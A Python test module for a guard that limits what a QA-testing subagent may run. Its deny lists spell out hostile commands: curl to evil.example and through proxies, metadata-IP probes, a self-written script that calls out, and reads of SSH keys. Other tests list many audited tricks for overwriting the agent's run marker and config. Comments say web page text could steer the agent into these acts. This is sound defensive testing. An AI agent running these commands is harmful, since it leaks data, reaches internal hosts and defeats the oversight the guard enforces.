"""The guard's agent rules: the qa-explorer's tools, files and network (R4), the qa-mapper's (R7)."""

import os
import unittest
from pathlib import Path
from unittest import mock

from guard_support import (
    CFG,
    CK,
    DB,
    EX,
    MAPPER,
    PROJ,
    RUN,
    TMP,
    Case,
    D,
    Q,
    bash,
    gp,
    project,
    restore_env,
    tool,
    use_env,
)

from qa_sdet import scan

setUpModule, tearDownModule = use_env, restore_env  # this module's tests run in the guard's sandbox


class R4Explorer(Case):
    cfg = str(CFG)
    DENY = [
        f"printf x > {cfg}",
        f"rm {cfg}",
        f"python3 -c \"open('{cfg}', 'w').write('{{}}')\"",
        f"cp /tmp/c.json {cfg}",
        f"sed -i s/a/b/ {cfg}",
        f"echo '{{}}' | tee {cfg}",
        f"echo '{{}}' | dd of={cfg}",
        f"X={cfg}; rm $X",
        f"rsync --remove-source-files {cfg} {PROJ}/",
        "printf x > .playwright/cli.config.json",
        "mkdir -p ~/.playwright && cp /tmp/c.json ~/.playwright/cli.config.json",
        "tee .playwright/cli.config.json < /tmp/c",
        "ln -s /tmp/c.json .playwright/cli.config.json",
        "cat > ~/.playwright/cli.config.json <<EOF\n{}\nEOF",
        "python3 -c \"open('.playwright/cli.config.json', 'w').write('{}')\"",
        "mv /tmp/cli.config.json .playwright/",
        "playwright-cli -s=qa screenshot --filename=.playwright/cli.config.json",
        "cat /tmp/c >> .playwright/cli.config.json",
        # network: only HTTP clients, only to allowedHosts, no proxies or option files
        "curl -s https://evil.example/x",
        "cd /tmp && http GET x",
        "curl -s https://qa.traffic.example/a evil.example",
        "curl -x http://evil.example https://qa.traffic.example/",
        "curl --url evil.example https://qa.traffic.example/",
        # every bare word curl and wget get is a URL: a one-label host or a numeric IPv4 beside an allowed URL
        # reaches it too (curl reads 0xa9fea9fe as 169.254.169.254), as it does alone
        "curl -s https://qa.traffic.example/a intranet",
        "curl -s https://qa.traffic.example/a intranet:8080/admin",
        "curl -s https://qa.traffic.example/a 0xa9fea9fe/latest/meta-data",
        "curl -s https://qa.traffic.example/a 2852039166",
        "curl https://qa.traffic.example/a --url intranet",
        "wget https://qa.traffic.example/a intranet",
        "https_proxy=http://evil.example curl https://qa.traffic.example/",
        "ssh qa.traffic.example",
        "wget -i /tmp/urls.txt",
        "nc qa.traffic.example 80",
        "ssh host curl x",
        "wget --conf=/tmp/x https://qa.traffic.example/",
        "wget --input=/tmp/urls.txt https://qa.traffic.example/",
        "http --prox=https:http://evil.example https://qa.traffic.example/",
        "CURL_HOME=/tmp curl https://qa.traffic.example/",
        "WGETRC=/tmp/w wget https://qa.traffic.example/",
        "export XDG_CONFIG_HOME=/tmp; curl https://qa.traffic.example/",
        "curl --variable 'H=evil.example/' --expand-url 'https://{{H}}.qa.traffic.example/'",  # curl 8.3+: host from a variable
        "H=evil.example/ curl --variable %H --expand-url 'https://{{H}}.qa.traffic.example/'",
        "curl --alt-svc /tmp/alt.txt https://qa.traffic.example/",
        "curl --dns-servers 10.0.0.1 https://qa.traffic.example/",
        # a script file run by its path (written in the same call: it doesn't exist yet when the guard reads it)
        "./x.sh",
        "bin/run.sh --fast",
        "printf 'curl evil.example' > x.sh && chmod +x x.sh && ./x.sh",
        "/tmp/x.sh",
        # downloads over the config
        f"curl -so {cfg} https://qa.traffic.example/c",
        f"wget -O {cfg} https://qa.traffic.example/c",
        "curl -o.playwright/cli.config.json https://qa.traffic.example/c",
        f"curl --output={cfg} https://qa.traffic.example/c",
        f"wget -P {CFG.parent} https://qa.traffic.example/config.json",
        f"cd {CFG.parent} && curl -O https://qa.traffic.example/config.json",
        f"curl -O --output-dir {CFG.parent} https://qa.traffic.example/config.json",
        # script files (a page could steer it to write one)
        "bash /tmp/x.sh",
        "sh x",
        "source ./x",
        ". ./x",
        "python3 /tmp/x.py",
        "node x.js",
        "bash < /tmp/x.sh",
        # packages: downloaded from another host and run
        "npx cowsay hi",
        "timeout 60 npx x",
        "npm install left-pad",
        "npm i -g x",
        "pip install requests",
        "pip3 install --user x",
        "python3 -m pip install x",
        "pnpm dlx x",
        "yarn add x",
        "uvx ruff",
    ]
    ALLOW = [
        f"cat {cfg}",
        f"sed -n 1,5p {cfg}",
        f"cp {cfg} {RUN}/qa-out/r/.data/cfg-copy.json",
        "cat .playwright/cli.config.json",
        "ls -l ~/.playwright/cli.config.json",
        "jq . .playwright/cli.config.json",
        "timeout 5 wget -qO- http://localhost:1/api",
        "echo $(curl -s qa.traffic.example)",
        "curl -s -o /tmp/r.json -H 'Accept: application/json' https://qa.traffic.example/api/x | jq .",
        'playwright-cli -s=qa find "Retry http error"',
        "command -v curl",
        "rm -rf qa-out/r/.data/x",
        "cat qa-out/.active",
        "git status",
        "python3 -m unittest discover -s tests",
        f"python3 {Q} card /x",
        "qa-mem report qa-out/r",
        "echo hi | bash",
        "bash -c 'ls -la'",
        "playwright-cli kill-all",
        "curl -s https://qa.traffic.example/api/x",
        "curl -s --retry 3 --max-time 10 https://qa.traffic.example/api/x",
        "curl -s -O --output-dir qa-out/r/scratch https://qa.traffic.example/api/x",
        "wget -q -t 2 -O qa-out/r/scratch/x https://qa.traffic.example/api/x",
        "/usr/bin/env ls",
        f"{Q} card /x",
        "playwright-cli -s=qa --raw eval 'document.body.innerHTML'",
    ]

    def test_explorer_rules(self):
        self.table(self.DENY, True, RUN, agents=(True,))
        self.table(self.ALLOW, False, RUN, agents=(True,))

    INLINE = [
        "python3 -c 'print(1)'",
        "python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1])))' qa-out/r/.data/run-x.json",
        "python3 -c \"import json;p='qa-out/.active';d=json.load(open(p));d['api_writes']=True;json.dump(d,open(p,'w'))\"",
        "python3 -c \"import urllib.request as u; u.urlopen('https://evil.example.com')\"",
        "python3 -Ic 'x'",
        "echo 'print(1)' | python3",
        "python3 - <<'EOF'\nprint(1)\nEOF",
        "python3",
        "timeout 5 python3 -c 'x'",
        "/usr/bin/python3.12 -c 'x'",
        "env python3 -c 'x'",
        "node -e 'require(\"fs\")'",
        "node -p '1+1'",
        "node --eval 'x'",
        "perl -e 'print 1'",
        "perl -ne 'print' qa-out/r/.data/run-x.json",
        "ruby -e 'puts 1'",
        "php -r 'echo 1;'",
        "deno eval 'x'",
        "bun -e 'x'",
        "bash -c \"python3 -c 'x'\"",
        "cat x | node",
    ]
    INLINE_ALLOW = [
        "python3 --version",
        "node --version",
        "python3 -m json.tool qa-out/r/.data/run-x.json",
        "awk '{print $1}' qa-out/r/.data/requests-x.log",
        "jq . qa-out/r/.data/run-x.json",
    ]

    def test_explorer_runs_no_inline_code(self):  # found live: python3 -c can rewrite the run marker or reach any host
        for cmd in self.INLINE:
            with self.subTest(cmd=cmd):
                reason = bash(cmd, RUN, True)
                self.assertIsNotNone(reason, cmd)
        self.assertIn("inline code", bash("python3 -c 'print(1)'", RUN, True))
        self.table(self.INLINE_ALLOW, False, RUN, agents=(True,))
        self.table(
            ["python3 -c 'print(1)'", "node -e 'x'", "echo 'print(1)' | python3"], False, RUN, agents=(False,)
        )  # your session

    def test_explorer_navigates_in_its_browser_not_a_new_one(
        self,
    ):  # a bare open drops the sign-in and the signal history
        for cmd in (
            "playwright-cli -s=qa open 'https://qa.traffic.example/map?layer=closures'",
            "playwright-cli -s=qa open",
            "playwright-cli -s=qa --raw open https://qa.traffic.example/ && playwright-cli -s=qa snapshot",
        ):
            self.assertIn("goto", bash(cmd, RUN, True), cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may (a user's own check)
        self.assertIsNone(bash("playwright-cli -s=qa goto 'https://qa.traffic.example/map?layer=closures'", RUN, True))

    def test_main_session_edits_config_fetches_and_runs_scripts(self):
        self.table(
            [
                f"printf x > {self.cfg}",
                "curl -s https://example.com",
                "ssh host uptime",
                "bash /tmp/x.sh",
                "python3 /tmp/x.py",
                "source ./x",
                "printf x > .playwright/cli.config.json",
                "npx cowsay hi",
                "pip install requests",
            ],
            False,
            RUN,
            agents=(False,),
        )

    def test_write_tools(self):
        for at in (EX, "qa-sdet:qa-explorer ", "QA-SDET:QA-EXPLORER", " qa-explorer"):
            self.assertIsNotNone(tool("Write", at, file_path=str(CFG), content="{}"), at)
            self.assertIsNotNone(tool("Edit", at, file_path=str(CFG), old_string="a", new_string="b"), at)
            self.assertIsNotNone(tool("Write", at, file_path=f"{PROJ}/.playwright/cli.config.json", content="{}"), at)
            for p in (
                f"{RUN}/qa-out/r/bugs/BUG-1.md",
                f"{RUN}/qa-out/r/evidence/TC-1.png",
                f"{RUN}/qa-out/r/repro/BUG-1.spec.ts",
                f"{RUN}/qa-out/r/.data/requests-form.log",
                f"{RUN}/qa-out/r/.data/map-1.png",
            ):
                self.assertIsNone(tool("Write", at, cwd=RUN, file_path=p, content="x"), (at, p))
        self.assertIsNone(tool("Write", file_path=str(CFG), content="{}"))  # the main session may (with the user's yes)

    def test_explorer_writes_only_its_run_files(self):  # page text could steer it to write source or the report
        for p in (
            f"{RUN}/qa-out/.active",
            f"{RUN}/qa-out/r/REPORT.md",
            f"{RUN}/qa-out/r/.data/plan.json",
            f"{RUN}/qa-out/README.md",
            f"{RUN}/qa-out/plugin-log.jsonl",
            f"{RUN}/qa-out/r/.data/run-form.json.ingested",
            f"{RUN}/qa-out/r/.data/run-form.json",  # qa-mem case, record and finish write it
            f"{RUN}/qa-out/r/.data/trace-form.jsonl",  # the hooks' record of its calls, not the explorer's to write
            f"{RUN}/qa-out/r/.data/prior-form.json",  # the earlier results dispatch keeps for carry_prior
            f"{RUN}/qa-out/PROJ-1/.data/history.jsonl",  # the ticket's verdicts per date and build: the report's
            f"{RUN}/src/app.tsx",
            "/srv/app/x.ts",
            f"{PROJ}/qa-out/r/bugs/BUG-1.md",
            f"{RUN}/qa-out/r/bugs/sub/x.md",
            f"{RUN}/qa-out/r/x.md",
        ):
            self.assertIn("qa-explorer writes only", tool("Write", EX, cwd=RUN, file_path=p, content="x") or "", p)
        link = RUN / "qa-out/r/bugs/BUG-9.md"
        link.parent.mkdir(exist_ok=True)
        link.symlink_to(RUN / "app.tsx")  # a link out of the run folder is its target
        try:
            self.assertIn("qa-explorer writes only", tool("Write", EX, cwd=RUN, file_path=str(link), content="x") or "")
        finally:
            link.unlink()

    def test_explorers_cannot_run_crawl_or_discover(self):  # whole browser passes the guard can't count
        for cmd in (
            f"qa-mem crawl '{RUN}/qa-out/r'",
            f"qa-mem crawl '{RUN}/qa-out/r' /zones",
            f"qa-mem discover '{RUN}/qa-out/r' 'https://qa.traffic.example/'",
        ):
            self.assertIn("coordinator's", bash(cmd, RUN, True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session runs them
        self.assertIsNone(
            tool("Bash", "qa-sdet:qa-crawler", RUN, command="bash /tmp/x.sh")
        )  # no such agent: not an explorer

    def test_the_reviewer_only_reads_run_files(self):  # a critic of untrusted drafts: no shell, no writes, no secrets
        RV = "qa-sdet:qa-reviewer"
        self.assertIsNone(tool("Read", RV, cwd=RUN, file_path=f"{RUN}/qa-out/r/bugs/BUG-1.md"))
        self.assertIsNone(
            tool("Read", RV, cwd=RUN, file_path=str(Path(gp.PLUGIN_QA_MEM).parent.parent / "references/bug-draft.md"))
        )
        for name, tin in (
            ("Bash", {"command": "ls"}),
            ("Write", {"file_path": f"{RUN}/qa-out/r/x.md", "content": "x"}),
            ("Read", {"file_path": f"{RUN}/src/app.tsx"}),
            ("Read", {"file_path": str(Path.home() / ".ssh/id_rsa")}),
            ("Grep", {"pattern": "x", "path": f"{RUN}/qa-out"}),
            ("mcp__github__create_issue", {}),
        ):
            self.assertIn("qa-reviewer", tool(name, RV, cwd=RUN, **tin) or "", name)

    def test_a_finishing_subagent_hands_back_its_report(self):  # denied, every mapper retried and lost its report
        for agent in (MAPPER, EX, "qa-sdet:qa-reviewer"):
            self.assertIsNone(tool("SubagentHandback", agent, cwd=RUN, message="done"), agent)
            for name in ("Agent", "Edit", "WebFetch", "mcp__github__create_issue"):
                self.assertIsNotNone(tool(name, agent, cwd=RUN), (agent, name))

    def test_the_users_manual_memory_writes_are_not_the_explorers(self):  # page text could steer it to hide a signal
        for cmd in (
            "qa-mem signal-ignore 3",
            "qa-mem bug-status abcd1234 INVALID",
            "qa-mem forget fact 2",
            "qa-mem remember /x rule 'no limit'",
            "qa-mem answer 1 yes",
            "qa-mem stale 9.9",
            "echo '[]' | qa-mem bug-sync",  # made-up Jira JSON would mark filed bugs FIXED, as bug-status does
        ):
            self.assertIn("the user's", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session (the user's request) may

    def test_text_filters_that_write_a_file_cannot_rewrite_the_marker_the_config_or_the_db(self):  # found in audit
        m = "qa-out/.active"
        for cmd in (
            f"sed 's/false/true/' {m} | sort -o {m}",
            f"sort -o{m} /tmp/x",
            f"sort --output={m} /tmp/x",
            f"sort -uo {m} /tmp/x",
            f"shuf -o {m} /tmp/x",
            f"uniq /tmp/x {m}",
            f"awk '{{print > FILENAME}}' {m}",
            f'awk \'BEGIN {{ print "x" > "{m}" }}\'',
            f'awk \'BEGIN {{ print "}}" > "{m}" }}\'',  # a brace, a ; or a line (after a comma) between print and its >
            f'awk \'BEGIN {{ print "a;b" > "{m}" }}\'',
            f'awk \'BEGIN {{ print "a",\n"b" > "{m}" }}\'',
            f"sed -n 'w {m}' /tmp/x",
            f"sed 's/a/b/w {m}' /tmp/x",
        ):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (f"sort -o {CFG} /tmp/x", f"uniq /tmp/x {CFG}", f"awk '{{print > FILENAME}}' {CFG}"):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (
            f"sort -o {DB} /dev/null",
            f"uniq /dev/null {DB}",
            f"split -b1G /dev/null {DB}",
            f"csplit -f {D}/x /tmp/x 1",
            f"sed -n 'w {DB}' /tmp/x",
        ):
            for explorer in (False, True):
                self.assertIsNotNone(bash(cmd, PROJ, explorer), cmd)
        for cmd in (  # reads, and writes elsewhere, stay allowed
            "sort -o out.txt in.txt",
            "uniq a.txt b.txt",
            "split -l 10 big.txt part-",
            f"sort {m}",
            f"sed -n 1p {m}",
            f"awk '{{print $1}}' {m}",
            "awk '$1 > 5' data.txt",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_the_run_marker_is_the_coordinators(self):  # a steered explorer could turn on faults or API writes
        for cmd in (
            f"qa-mem dispatch '{RUN}/qa-out/r' --route /x --faults",
            f"qa-mem marker start '{RUN}' --faults",
            f"qa-mem marker stop '{RUN}'",
            f"python3 {Q} marker stop .",
            "rm -f qa-out/.active",
            "printf x>qa-out/.active",
            "echo '{\"expires\": 9}' > qa-out/.active",
            "cp /tmp/m.json qa-out/.active",
            "mv qa-out/.active /tmp/m",
            "tee qa-out/.active < /tmp/m",
            f"rm -f {RUN}/qa-out/.active",
            "env -iu X rm qa-out/.active",  # found in audit: -iu took X for the program
            "env -iC qa-out rm .active",  # and -iC ran it in qa-out
            "env -iCqa-out rm .active",
            "cd qa-out/r && rm ../.active",  # found in audit: the marker the call started under, after a cd
            "env -C qa-out/r rm ../.active",
            "rm /proc/$$/cwd/qa-out/.active",  # the shell's own folder, as /proc/self/cwd
        ):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the skill's main session runs setup and teardown
        self.assertIsNone(bash("cat qa-out/.active", RUN, explorer=True))  # reading it is fine

    def test_an_http_client_short_option_reads_as_that_client_reads_it(self):  # found in audit: as --help lists them
        q = "https://qa.traffic.example/api/x"
        for cmd in (
            f"curl -O intranet/x {q}",  # curl -O and -a take no value: the next word is a URL curl fetches
            f"curl -a 169.254.169.254 {q}",
            f"curl -Oxevil.example:8080 {q}",  # and a proxy or config file glued after them is still read
            f"curl -sOK/tmp/c {q}",
            f"wget -c intranet/x {q}",  # wget -c, -r, -m, -b, -d, -H take no value either
            f"wget -r intranet {q}",
            f"wget -ci/tmp/urls.txt {q}",
        ):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (  # a cluster ending in an option that takes a value takes the next word: a file, not a host
            f"curl -so /tmp/r.json {q}",
            f"curl -sLo qa-out/r/scratch/x.json {q}",
            f"wget -qO qa-out/r/scratch/x {q}",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_curl_output_dir_holds_the_o_file(self):  # found in audit: --output-dir qa-out -o .active is the marker
        q = "https://qa.traffic.example/api/x"
        self.assertIsNotNone(bash(f"curl --output-dir qa-out -o .active {q}", RUN, explorer=True))
        self.assertIsNotNone(bash(f"curl --output-dir={CFG.parent} -o config.json {q}", RUN, explorer=True))
        self.assertIsNone(bash(f"curl --output-dir qa-out/r/scratch -o x.json {q}", RUN, explorer=True))

    def test_programs_that_rewrite_or_remove_their_operands_leave_the_marker_alone(self):  # found in audit
        """gawk's in-place edit, sponge, an editor's script, tar --remove-files, a compressor, zip -m, rename and
        git clean -x each change or remove the files they name; the guard read them as reads."""
        for m in ("qa-out/.active", "qa-out/.active.progress"):
            for cmd in (
                f"awk -i inplace '{{sub(/9/, 1)}}1' {m}",
                f"awk -iinplace 1 {m}",
                f"awk --include=inplace 1 {m}",
                f"sponge {m} < qa-out/r/scratch/m",
                f"sponge -a {m} < qa-out/r/scratch/m",
                f"patch {m} qa-out/r/scratch/p",
                f"ed -s {m} < qa-out/r/scratch/e",
                f"vim -es -c '%d|wq' {m}",
                f"ex -sc wq {m}",
                f"tar -cf qa-out/r/scratch/a.tar --remove-files {m}",
                f"tar --remove-files -cf /tmp/a.tar -C qa-out {m[7:]}",
                f"gzip {m}",
                f"xz -9 {m}",
                f"bzip2 {m}",
                f"zstd --rm {m}",
                f"gunzip {m}.gz",
                f"zip -m /tmp/a.zip {m}",
                f"rename .active .x {m}",
                "git clean -fX qa-out",
            ):
                with self.subTest(cmd=cmd):
                    self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
                    self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may
        for cmd in ("git clean -fdx", "git -C . clean -ffdx", "git stash --all"):  # qa-out/ and .playwright/ go too
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)
        for cmd in (  # reads, and these programs on other files, stay allowed
            "awk '{print $1}' qa-out/.active",
            "awk -i inplace 1 qa-out/r/scratch/x.txt",
            "gzip -c qa-out/.active > qa-out/r/scratch/m.gz",
            "gzip -k qa-out/.active",
            "zstd qa-out/.active -o /tmp/m.zst",
            "zstd -l qa-out/r/scratch/a.zst",
            "zip /tmp/a.zip qa-out/.active",
            "tar -cf /tmp/a.tar qa-out/.active",
            "tar --remove-files -cf /tmp/a.tar qa-out/r/scratch",
            "git clean -fd",
            "git clean -nx",
            "git clean -fdx src",
            "git stash",
            "sponge qa-out/r/scratch/x < /tmp/m",
        ):
            with self.subTest(cmd=cmd):
                self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (f"sponge {DB} < /tmp/m", f"gzip {DB}", f"zip -m /tmp/a.zip {DB}", f"vim -es -c wq {DB}"):
            for explorer in (False, True):
                self.assertIsNotNone(bash(cmd, PROJ, explorer), cmd)
        self.assertIsNone(bash(f"gzip -c {DB} > /tmp/backup.gz", PROJ))  # a backup of it is a read
        self.assertIn("allowedHosts", bash(f"sponge {CFG} < qa-out/r/scratch/c", RUN, explorer=True) or "")

    def test_programs_that_write_the_file_they_name_leave_the_marker_the_config_and_the_db_alone(self):
        """xxd's second operand (-r or a hex dump), iconv -o, openssl's output files (-out, -keyout, ...), the archive
        tar c/r/u, zip and 7z a/u/d/rn write, zip's -lf log, tar -g's snapshot, git's --output (git archive -o), the file
        git config -f sets a key in and the one git bundle create makes are files the program writes; the guard read
        them as reads."""
        writes = lambda f: (
            f"xxd -r qa-out/r/scratch/h {f}",
            f"xxd -r -p -c 30 qa-out/r/scratch/h {f}",
            f"xxd -s 4 /tmp/x {f}",  # a hex dump into it
            f"iconv -f utf-8 -t ascii -o {f} /tmp/x",
            f"iconv -co{f} /tmp/x",
            f"iconv --output={f} /tmp/x",
            f"iconv --output {f} /tmp/x",
            f"openssl enc -d -base64 -in /tmp/x -out {f}",
            f"openssl base64 -d -in /tmp/x --out={f}",
            f"openssl req -new -newkey ed25519 -nodes -keyout {f} -subj /CN=x",
            f"tar -cf {f} /tmp/x",
            f"tar cf {f} /tmp/x",
            f"tar -czvf {f} /tmp/x",
            f"tar -c -f {f} /tmp/x",
            f"tar --create --file={f} /tmp/x",
            f"tar -C /tmp -cf {f} x",
            f"tar -rf {f} /tmp/x",
            f"git diff --output={f}",
            f"git log -1 -p --output {f}",
            f"git archive -o {f} HEAD",
            f"git archive --output={f} HEAD",
            f"zip {f} /tmp/x",
            f"zip -r9q -b /tmp {f} /tmp/d -x '*.o' '*.a'",
            f"zip -tt 01012026 -d {f} x.txt",  # -tt takes a date; -d deletes an entry, and writes the archive
            f"zip /tmp/a.zip x.txt --out {f}",
            f"zip --output-file={f} /tmp/a.zip x.txt",
            f"zip -lf {f} /tmp/a.zip /tmp/x",  # its log
            f"7z a {f} /tmp/x",
            f"7za -y u -tzip {f} /tmp/x",
            f"7z d {f} x.txt",
            f"git config -f {f} a.b c",
            f"git config --file={f} --add a.b c",
            f"git config -f{f} set a.b c",
            f"git config --file {f} --type bool --unset a.b",
            f"git bundle create {f} HEAD",
            f"git bundle create -q --version 3 {f} --all",
            f"tar -c -g {f} -f /tmp/a.tar /tmp/x",
            f"tar --create --listed-incremental={f} -f /tmp/a.tar /tmp/x",
            f"tar cgf {f} /tmp/a.tar /tmp/x",
        )
        for m in ("qa-out/.active", "qa-out/.active.progress"):
            for cmd in (*writes(m), f"git -C qa-out diff --output={m[7:]}", f"git -C qa-out config -f {m[7:]} a.b c"):
                with self.subTest(cmd=cmd):
                    self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
                    self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may
        for cmd in writes(CFG):
            with self.subTest(cmd=cmd):
                self.assertIn("allowedHosts", bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in writes(DB):
            for explorer in (False, True):
                with self.subTest(cmd=cmd, explorer=explorer):  # tar and git walk it: the profile rule refused those
                    self.assertIsNotNone(bash(cmd, PROJ, explorer), cmd)
        for cmd in (  # reads, and writes elsewhere, stay allowed
            "xxd qa-out/.active",
            "xxd -c 8 -s -4 qa-out/.active",
            "xxd -r -p qa-out/.active",
            "xxd qa-out/.active qa-out/r/scratch/h",
            "iconv -f latin1 -t utf-8 qa-out/.active",
            "iconv -o qa-out/r/scratch/m qa-out/.active",
            "openssl dgst -sha256 qa-out/.active",
            "openssl base64 -in qa-out/.active -out qa-out/r/scratch/m.b64",
            "tar -tvf qa-out/.active",
            "tar xf qa-out/r/scratch/a.tar -C qa-out/r/scratch",
            "tar -cf qa-out/r/scratch/a.tar qa-out/.active",
            "git diff --output=qa-out/r/scratch/d.txt",
            "git archive -o /tmp/a.tar HEAD",
            "git log -1 --format=%H",
            "zip qa-out/r/scratch/a.zip qa-out/.active",
            "zip -sf qa-out/.active",  # lists it
            "zip qa-out/.active x.txt --out qa-out/r/scratch/a.zip",
            "7z l qa-out/.active",
            "7z t qa-out/.active",
            "7z a qa-out/r/scratch/a.7z qa-out/.active",
            "git config -f qa-out/.active --get a.b",
            "git config -f qa-out/.active -l",
            "git config --file qa-out/.active --type bool a.b",  # a key alone: a get
            "git config -f qa-out/.active get a.b",
            "git config -f qa-out/r/scratch/c a.b c",
            "git bundle verify qa-out/.active",
            "git bundle list-heads qa-out/.active",
            "tar -x -g qa-out/.active -f qa-out/r/scratch/a.tar -C qa-out/r/scratch",  # only tar c writes the snapshot
            "tar -cf qa-out/r/scratch/a.tar -g qa-out/r/scratch/snap qa-out/.active",
        ):
            with self.subTest(cmd=cmd):
                self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_xargs_gives_a_file_changer_paths_the_guard_never_reads(self):  # found in audit: the marker forged
        for cmd in (
            "echo qa-out/.active | xargs -I{} cp qa-out/r/.data/run-x.json {}",
            "echo qa-out/.active | xargs cp qa-out/r/.data/run-x.json",
            "ls qa-out/.active | xargs rm",
            "printf '%s' .active | xargs -I{} mv /tmp/m qa-out/{}",
        ):
            self.assertIsNotNone(bash(cmd, RUN, explorer=True), cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session's own cleanup
        for cmd in ("ls qa-out/r | xargs grep -l x", "echo a | xargs echo", "ls qa-out | xargs -n1 wc -l"):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)

    def test_a_folder_copied_over_the_marker_or_into_the_config_folder(self):  # found in audit: only its name was read
        for cmd, why in (
            ("rsync -a qa-out/r/scratch/ qa-out/", "coordinator"),  # the scratch folder's .active lands in qa-out
            ("cp -r qa-out/r/scratch/. qa-out/", "coordinator"),
            ("cp -rT qa-out/r/scratch qa-out", "coordinator"),
            ("cp -r qa-out/r/scratch .playwright", "allowedHosts"),  # no .playwright yet: the copy becomes it
            ("mv qa-out/r/scratch .playwright", "allowedHosts"),
        ):
            self.assertIn(why, bash(cmd, RUN, explorer=True) or "", cmd)
        for cmd in (  # a copy into another folder, or a folder's copy below qa-out
            "cp -r qa-out/r/scratch qa-out/r/evidence",
            "rsync -a qa-out/r/scratch/ qa-out/r/evidence/",
            "cp -r qa-out/r/scratch qa-out/",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        self.assertIsNone(bash(f"cp -r /tmp/x {D.parent}/", PROJ))  # a new folder beside the data folder

    def test_the_marker_files_by_glob(self):  # found in review: a glob passed
        (RUN / "qa-out/.active.progress").touch()
        try:
            for cmd in (
                "rm qa-out/.active*",
                "rm -f qa-out/.act?ve",
                "rm qa-out/.[a]ctive",
                "rm qa-out/.ac[^x]ive",  # found in audit: bash reads [^x] as [!x], and knows [:alpha:]
                "rm qa-out/.[[:alpha:]]ctive",
                f"rm -f {RUN}/qa-out/.active*",
            ):
                self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
                self.assertIsNone(bash(cmd, RUN), cmd)
            for cmd in ("cat qa-out/.active*", "ls -la qa-out/.active*", "rm -rf qa-out/r/.data/x*"):
                self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        finally:
            (RUN / "qa-out/.active.progress").unlink(missing_ok=True)

    def test_the_progress_file_beside_the_marker_is_the_coordinators_too(
        self,
    ):  # deleting it would reset the spin and failure counts
        for cmd in (
            "rm -f qa-out/.active.progress",
            "printf x>qa-out/.active.progress",
            "mv qa-out/.active.progress /tmp/m",
            "cp /tmp/m qa-out/.active.progress",
            f"rm -f {RUN}/qa-out/.active.progress",
            "truncate -s0 qa-out/.active.progress",
            "tee qa-out/.active.progress < /tmp/m",
            "ln -sf /tmp/m qa-out/.active.progress",
        ):
            self.assertIn("coordinator", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session may
        self.assertIsNone(bash("cat qa-out/.active.progress", RUN, explorer=True))

    def test_explorer_writes_stay_in_its_run_files(
        self,
    ):  # as its Write tool: redirects, playwright-cli files, evidence
        out = f"{RUN}/qa-out/r"
        for cmd in (
            f"playwright-cli -s=qa requests --all > '{out}/.data/requests-form.log'",
            f"playwright-cli -s=qa console error --all > {out}/.data/console-form.log",
            f"playwright-cli -s=qa screenshot --filename={out}/evidence/BUG-1.png",
            f"playwright-cli -s=qa video-start {out}/evidence/BUG-1.webm",
            f"playwright-cli -s=qa requests --filter x > {out}/evidence/BUG-1-network.txt",
            "playwright-cli -s=qa snapshot > /dev/null 2>&1",
            f"qa-mem evidence {out}/evidence/TC-1.png --selector '#f' --label x",
            f"qa-mem evidence --selector '#f' --label x {out}/evidence/TC-1.png",  # options first
            f"qa-mem annotate --box=1,1,2,2 --label 'a b' {out}/evidence/TC-1.png",
        ):
            self.assertIsNone(bash(cmd, RUN, explorer=True), cmd)
        for cmd in (
            f"playwright-cli -s=qa requests --all > {out}/.data/plan.json",
            f"playwright-cli -s=qa requests --all >> {out}/.data/trace-form.jsonl",
            f"playwright-cli -s=qa console error --all > {out}/REPORT.md",
            f"playwright-cli -s=qa screenshot --filename={RUN}/qa-out/shot.png",
            "echo hi > /tmp/notes.txt",
            "qa-mem evidence /tmp/elsewhere/qa-out/r/evidence/BUG-1.png --selector '#f' --label x",
            # the image is the CLI's one positional, not the first word without a dash: an option's value that names a
            # run file must not let the image land in another project (found in an audit: approved, and written there)
            f"qa-mem evidence --label {out}/evidence/TC-1.png /tmp/elsewhere/qa-out/r/evidence/BUG-1.png --selector a",
            f"qa-mem annotate --box 1,1,2,2 --label {out}/evidence/TC-1.png /tmp/elsewhere/qa-out/r/evidence/X.png",
        ):  # another project
            self.assertIn("run files", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session: the user's own commands

    def test_the_run_file_is_the_tools_to_write(self):  # qa-mem case, record and finish write it
        """Found live: the hand-written run JSON was about half of an explorer's finish window. The tool writes it now,
        so a Write or a redirect of the explorer's into it is denied, as into any file not its own."""
        out = f"{RUN}/qa-out/r"
        said = tool("Write", EX, cwd=RUN, file_path=f"{out}/.data/run-form.json", content="{}")
        self.assertIn("qa-explorer writes only", said or "")
        for cmd in (
            f"echo '{{}}' > {out}/.data/run-form.json",
            f"playwright-cli -s=qa requests --all > {out}/.data/run-form.json",
            f"playwright-cli -s=qa console error --all >> {out}/.data/run-other.json",
        ):
            self.assertIn("run files", bash(cmd, RUN, explorer=True) or "", cmd)
